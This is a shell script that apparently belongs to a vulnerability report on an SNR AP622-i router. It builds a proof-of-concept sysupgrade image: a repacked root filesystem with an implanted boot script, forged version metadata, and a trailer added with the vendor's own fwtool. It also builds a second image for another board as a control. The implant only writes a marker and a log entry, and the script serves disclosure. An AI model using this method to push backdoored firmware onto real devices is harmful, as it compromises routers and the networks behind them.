#!/usr/bin/env bash
# Build the PoC sysupgrade images on the host (static work only, no device involved).
#   evil.bin            : vendor tar layout, "root" member replaced by a backdoored SquashFS, forged metadata
#   ctrl_otherboard.bin : same tar, metadata names another board (negative control)
# The fwtool trailer is appended with the VENDOR's own aarch64 fwtool (usr/bin/fwtool) run under qemu-aarch64.
# Usage: craft.sh <_work>      (needs <_work>/rootfs from unsquashfs and <_work>/unpack from tar)
set -euo pipefail
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
W="$1"
rm -rf "$W/craft"; mkdir -p "$W/craft"; cd "$W/craft"
mkdir rootfs_evil && cp -a "$W/rootfs/." rootfs_evil/
cat > rootfs_evil/etc/init.d/poc_backdoor <<'BD'
#!/bin/sh /etc/rc.common
# PoC marker implanted through an unsigned firmware image (CVE report B15-13)
START=96
boot() {
	echo "poc_backdoor: executed at boot from an unsigned (attacker-supplied) firmware image" >> /etc/poc_backdoor
	logger -t poc_backdoor "implanted init script ran (uid $(id -u))"
}
BD
chmod 755 rootfs_evil/etc/init.d/poc_backdoor
sed -i "s/^DISTRIB_RELEASE=.*/DISTRIB_RELEASE='9.9.9'/; s/^DISTRIB_REVISION=.*/DISTRIB_REVISION='9.9.9-poc-backdoored'/" rootfs_evil/etc/openwrt_release
mksquashfs rootfs_evil root_evil -comp xz -b 262144 -all-root -noappend -no-progress -p 'dev/console c 600 0 0 5 1' >/dev/null
rm -rf rootfs_evil
U="$W/unpack"
for name in evil ctrl_otherboard; do
	[ "$name" = evil ] && cat > meta.json <<'M'
{  "supported_devices":["snr-ap622-i"], "version": { "dist": "NWS", "version": "9.9.9", "revision": "9.9.9-poc-backdoored", "board": "mediatek", "customid": "" } }
M
	[ "$name" = ctrl_otherboard ] && cat > meta.json <<'M'
{  "supported_devices":["snr-cpe-ax2"], "version": { "dist": "NWS", "version": "9.9.9", "revision": "9.9.9-poc-backdoored", "board": "mediatek", "customid": "" } }
M
	tar --format=gnu -cf $name.bin -C "$U" sysupgrade-snr-ap622-i/CONTROL
	tar --format=gnu -rf $name.bin -C "$U" sysupgrade-snr-ap622-i/kernel
	tar --format=gnu -rf $name.bin -C "$W/craft" --transform 's|^root_evil$|sysupgrade-snr-ap622-i/root|' root_evil
	printf '%s: ' "$name"; qemu-aarch64 -L "$W/rootfs" "$W/rootfs/usr/bin/fwtool" -q -I meta.json $name.bin
	qemu-aarch64 -L "$W/rootfs" "$W/rootfs/usr/bin/fwtool" -q -i /dev/stdout $name.bin; echo "  (vendor fwtool read-back rc=$?)"
done
sha256sum evil.bin ctrl_otherboard.bin "$U/sysupgrade-snr-ap622-i/root" root_evil
